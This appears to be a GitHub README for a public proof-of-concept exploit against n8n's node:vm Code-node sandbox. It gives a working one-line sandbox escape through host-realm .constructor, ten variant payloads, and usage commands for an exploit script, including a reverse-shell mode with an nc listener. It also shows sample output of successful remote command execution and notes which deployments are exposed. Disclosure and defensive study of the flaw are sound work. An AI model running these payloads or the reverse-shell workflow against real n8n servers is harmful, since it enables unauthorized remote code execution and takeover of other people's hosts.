<div align="center">

# n8n VM Sandbox Escape &rarr; RCE

<img src="https://img.shields.io/badge/n8n-1.70.0--3.6.0-red?style=for-the-badge" alt="Affected">
<img src="https://img.shields.io/badge/Type-VM%20Escape-black?style=for-the-badge" alt="Type">

**Escape the `node:vm` sandbox. Get full RCE on the runner host. One line.**

</div>

> [!WARNING]
> **Disclosure:** This vulnerability was reported to the n8n security team. They reviewed it and responded that **it does not qualify as a security vulnerability**. Since the vendor does not consider this a security issue, this PoC is being published publicly.

---

## The Bug

n8n sandboxes user code with `node:vm` + prototype hardening + constructor freezing. **None of it matters.**

```javascript
require.constructor('return process')().mainModule.require('child_process').execSync('id')
```

One property access. Full RCE.

---

## How The Escape Works

```
 ╔═══════════════════════════╗         ╔═══════════════════════════╗
 ║     SANDBOX (node:vm)     ║         ║       HOST REALM          ║
 ║                           ║         ║                           ║
 ║  require ─────────────────╫── .constructor ──▶ Function (host)  ║
 ║  Buffer ──────────────────╫── .constructor ──▶       │          ║
 ║  setTimeout ──────────────╫── .constructor ──▶       │          ║
 ║  TextDecoder ─────────────╫── .constructor ──▶       │          ║
 ║  ... (14 objects total)   ║         ║        ▼          ║
 ║                           ║         ║   process.mainModule      ║
 ║  ✘ frozen Function        ║         ║   .require('child_process') ║
 ║  ✘ frozen Object          ║         ║   .execSync('whoami')     ║
 ║  ✘ no eval                ║         ║        │                  ║
 ║  ✘ no __proto__           ║         ║        ▼                  ║
 ║                           ║         ║   ☠ GAME OVER             ║
 ╚═══════════════════════════╝         ╚═══════════════════════════╝
```

> [!NOTE]
> **Why it works:**
> - n8n injects **14+ host-realm objects** into the sandbox (`require`, `Buffer`, `setTimeout`...)
> - `.constructor` on any of them returns the **host** `Function` — not the frozen sandbox copy
> - `Function('return process')()` compiles and runs **in the host realm**
> - `process.mainModule.require('child_process')` bypasses the allowlist entirely
> - Every "protection" in the sandbox is irrelevant — **they all guard the wrong realm**

---

## Quick Start

```bash
pip install requests
```

<table>
<tr>
<td><b>Mode</b></td>
<td><b>Command</b></td>
</tr>
<tr>
<td>Single Command</td>
<td>

```bash
python3 exploit.py --url https://target.com -e user@example.com -p pass --cmd 'id'
```

</td>
</tr>
<tr>
<td>Reverse Shell</td>
<td>

```bash
# Listener
nc -lvnp 4444

# Exploit
python3 exploit.py --url https://target.com -e user@example.com -p pass \
    --reverse-shell --lhost YOUR_IP --lport 4444
```

</td>
</tr>
<tr>
<td>Interactive</td>
<td>

```bash
python3 exploit.py --url https://target.com -e user@example.com -p pass --interactive
```

</td>
</tr>
</table>

---

## Example Output

```
  ███╗   ██╗ █████╗ ███╗   ██╗    ██████╗  ██████╗███████╗
  ████╗  ██║██╔══██╗████╗  ██║    ██╔══██╗██╔════╝██╔════╝
  ██╔██╗ ██║╚█████╔╝██╔██╗ ██║    ██████╔╝██║     █████╗
  ██║╚██╗██║██╔══██╗██║╚██╗██║    ██╔══██╗██║     ██╔══╝
  ██║ ╚████║╚█████╔╝██║ ╚████║    ██║  ██║╚██████╗███████╗
  ╚═╝  ╚═══╝ ╚════╝ ╚═╝  ╚═══╝    ╚═╝  ╚═╝ ╚═════╝╚══════╝

[*] Target: https://target.com
[+] Target is up
[*] Authenticating...
[+] Authenticated
[*] Executing: id
[+] Workflow: abc123

============================================================
  RCE SUCCESS — VM SANDBOX ESCAPED
============================================================
  Command:   id
  Output:    uid=1000(runner) gid=1000(runner) groups=1000(runner)
  PID:       24
  UID:       1000
  Platform:  linux / x64
  Node:      Node v22.12.0
  CWD:       /home/runner
============================================================
```

---

## Who Is Affected?

The core vulnerability (host-realm objects leaking `.constructor`) exists in the **code itself** — it is never fixed at the code level. The only protection is an **external** V8 engine flag.

### Directly Exploitable

| Scenario | Why |
|:---|:---|
| Manual runner start (`node start.js`) | `start.ts` does **not** self-enforce the V8 flag |
| Custom / bare-metal deployment without Docker | The flag only lives in `n8n-task-runners.json` (Docker config) |
| Older versions before the flag was added | No protection existed at all |
| Any setup missing `--disallow-code-generation-from-strings` | This is the **only** thing blocking exploitation |

### Protected by External Flag Only (not by code)

| Scenario | What Protects It |
|:---|:---|
| Docker external runner (default) | V8 flag in `n8n-task-runners.json` blocks `Function('...')` |
| Internal mode | `task-runner-process-js.ts:39` passes the flag |

> [!IMPORTANT]
> **The runner never verifies the flag is active.** It runs the same with or without it. This means:
> - A Node.js update that changes the flag behavior → exploitable again
> - Removing the flag from the config → exploitable, silently, no warning
> - Running the runner binary directly → exploitable, no error
> - The code has **zero** self-defense — it fully trusts an external flag it never checks

**TL;DR:** Any n8n instance where a user can create a Code node + the runner runs without `--disallow-code-generation-from-strings` = **instant RCE**.

---

## All Entry Points

> Blocking one object doesn't fix it — **any** host-realm object escapes:

```javascript
require.constructor('return process')()       // ✅
Buffer.constructor('return process')()        // ✅
setTimeout.constructor('return process')()    // ✅
setInterval.constructor('return process')()   // ✅
setImmediate.constructor('return process')()  // ✅
TextDecoder.constructor('return process')()   // ✅
TextEncoder.constructor('return process')()   // ✅
FormData.constructor('return process')()      // ✅
btoa.constructor('return process')()          // ✅
atob.constructor('return process')()          // ✅
```

---

<div align="center">

> [!CAUTION]
> This tool is for **authorized security testing only**.
> Only use against systems you own or have explicit written permission to test.

</div>
